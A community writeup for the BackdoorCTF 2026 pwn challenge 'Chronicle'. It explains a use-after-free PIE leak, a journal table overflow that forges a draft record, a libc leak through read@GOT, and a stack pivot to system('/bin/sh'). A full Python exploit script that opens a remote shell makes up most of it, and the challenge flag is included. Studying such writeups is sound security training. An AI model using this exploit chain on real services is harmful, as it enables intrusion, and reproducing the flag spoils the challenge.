# Writeup — Chronicle (Pwn, 271 pts)

> **Source:** [krauq — BackdoorCTF 2026](https://ctf.krauq.com/backdoorctf-2026) (community writeup).
> Text and code are the author's; only paths and local-run notes were adapted to this archive.

- **Challenge:** Pwn / Chronicle — 271 pts, 342 solves · [`../description.md`](../description.md)
- **Handout:** [`../files/`](../files) (1 file)
- **Local instance:** `nc 127.0.0.1 6025` — original endpoint is offline; see [`../recreate/`](../recreate)
- **Run it:** `cd "Pwn/Chronicle/recreate/server" && socat -T600 TCP-LISTEN:6025,reuseaddr,fork EXEC:"./run.sh"`
- **Note:** the scripts below still point at the original host (`136.71.x.x`); swap in `127.0.0.1` + the local port above to run them against the recreation.

---

## Description

The service stores drafts and journal entries, including closed versions.

## Solution

Closing a draft did not make it disappear from `find_any()`. A freed 0x100-byte draft slot could be reused by a display object, and `read 0 24 8` then exposed its `render_entry` pointer. That gave the PIE base.

The journal count exceeds the 128-entry table. Entry 128 overlaps the bundle, and `upload 24` places a forged draft record there. Its data pointer targets `read@GOT` to leak libc. The same record writes a ROP chain and a context whose stack pointer targets writable board state. `show` triggers the pivot and `system("/bin/sh")` returns the flag.

**Process**

1. Close a draft and allocate a display object of the same size. `find_any()` still follows the stale draft pointer. Reading the recycled slot exposes the display's `render_entry` callback and fixes the PIE base.
2. Add journal entries until `draft_count` passes the 128-entry table. Entry 128 aliases the bundle rather than another journal slot. `upload 24` writes fields interpreted as a draft record into that overlap.
3. Point the forged record's data field at `read@GOT` and read it to obtain the bundled libc base. Use the same arbitrary-write path to place a ROP chain near `board_state+0xff0`, set `board_state+0x40` to the pivot and `board_state+0x48` to the chain.
4. Trigger `show`. The display callback pivots into `system("/bin/sh")`; the remote shell reads the flag file. The local shell marker was checked before the live run.

Builds the forged journal entry, leaks a runtime address, and redirects the final callback.

```python
#!/usr/bin/env python3
"""Static-analysis-derived Chronicle exploit; requires endpoint validation."""
import socket
import struct

HOST = "136.71.32.116"
PORT = 6025
PROMPT = b"chronicle# "


def p64(value):
    return struct.pack("<Q", value)


def u64(value):
    return struct.unpack("<Q", value)[0]


class Session:
    def __init__(self):
        self.sock = socket.create_connection((HOST, PORT), timeout=10)
        self.sock.settimeout(10)
        self.pending = b""
        self.until(PROMPT)

    def until(self, marker):
        while marker not in self.pending:
            block = self.sock.recv(4096)
            if not block:
                raise EOFError(self.pending)
            self.pending += block
        pos = self.pending.index(marker) + len(marker)
        result, self.pending = self.pending[:pos], self.pending[pos:]
        return result

    def command(self, line, body=b""):
        self.sock.sendall(line.encode() + b"\n" + body)
        return self.until(PROMPT)[:-len(PROMPT)]

    def read(self, index, offset, length):
        data = self.command(f"read {index} {offset} {length}")
        if len(data) != length + 1 or not data.endswith(b"\n"):
            raise RuntimeError(f"unexpected read response: {data!r}")
        return data[:-1]

    def fake_draft(self, address):
        entry = p64(address) + p64(0x800) + struct.pack("<II", 1, 0)
        assert self.command("upload 24", entry) == b"uploaded\n"


def main():
    io = Session()

    # A closed normal draft remains readable through find_any(). The display
    # allocation has the same 0x100 request size and stores render_entry +0x18.
    assert io.command("draft add 256").startswith(b"draft ")
    assert io.command("draft close 0") == b"closed\n"
    assert io.command("display add") == b"display ready\n"
    render = u64(io.read(0, 24, 8))
    pie = render - 0x1210
    if pie & 0xfff:
        raise RuntimeError(f"unexpected render pointer: {render:#x}")

    # journal add increments draft_count without the 128-entry limit.
    # Entry 128 begins at bundle, so upload can replace it with a draft record.
    for _ in range(128):
        assert io.command("journal add").startswith(b"journal ")
        assert io.command("journal close") == b"journal closed\n"

    io.fake_draft(pie + 0x6fa0)  # read@GOT
    libc_read = u64(io.read(128, 0, 8))
    libc = libc_read - 0x11bce0
    if libc & 0xfff:
        raise RuntimeError(f"unexpected libc read pointer: {libc_read:#x}")

    io.fake_draft(pie + 0xbff0)  # high in writable board_state; room for stack growth
    rop = b"".join(p64(x) for x in (
        libc + 0x10f84b,   # pop rdi; ret; pivot lands here
        libc + 0x1cc42f,   # "/bin/sh"
        libc + 0x58750,    # system
    ))
    assert io.command("edit 128 0 24", rop) == b"edited\n"
    io.fake_draft(pie + 0xb040)
    assert io.command("edit 128 0 16", p64(pie + 0x30d0) + p64(pie + 0xbff0)) == b"edited\n"
    io.sock.sendall(b"show\n")
    # The shell inherits the socket. Inspect the remote challenge filesystem.
    io.sock.sendall(b"pwd; ls -la; cat /flag /flag.txt flag flag.txt 2>/dev/null\n")
    io.sock.settimeout(3)
    try:
        while True:
            data = io.sock.recv(4096)
            if not data:
                break
            print(data.decode("utf-8", "replace"), end="", flush=True)
    except socket.timeout:
        pass


if __name__ == "__main__":
    main()
```

**Flag:** `flag{you_think_im_crazy_the_way_ive_been_cooking_this}`
